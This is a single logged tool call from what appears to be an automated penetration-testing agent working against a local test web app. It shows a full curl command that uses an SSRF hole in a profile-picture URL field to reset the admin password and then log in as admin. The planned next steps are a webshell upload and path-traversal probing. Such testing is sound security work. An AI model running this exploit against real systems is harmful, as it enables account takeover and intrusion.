# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, check if SSRF via profile_picture_url triggers password reset","directly_call_identifier":"profile_ssrf_localhost_reset","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"curl -s -b /tmp/cookies.txt -X POST 'http://127.0.0.1:32834/profile' -F 'first_name=Test' -F 'last_name=Admin' -F 'email=testadmin@test.com' -F 'profile_picture_url=http://localhost:32834/reset_password?username=admin\u0026newpassword=Hacked123!' -D - \u0026\u0026 echo '---LOGIN_TEST---' \u0026\u0026 curl -s -c /tmp/cookies2.txt -X POST 'http://127.0.0.1:32834/login' -d 'username=admin\u0026password=Hacked123!' -D - | head -20","timeout":15},"next_movements":[{"content":"上传webshell文件测试代码执行","id":"profile_upload_webshell","op":"add"},{"content":"测试上传文件路径遍历与直接访问","id":"profile_path_traversal","op":"add"}]}
```

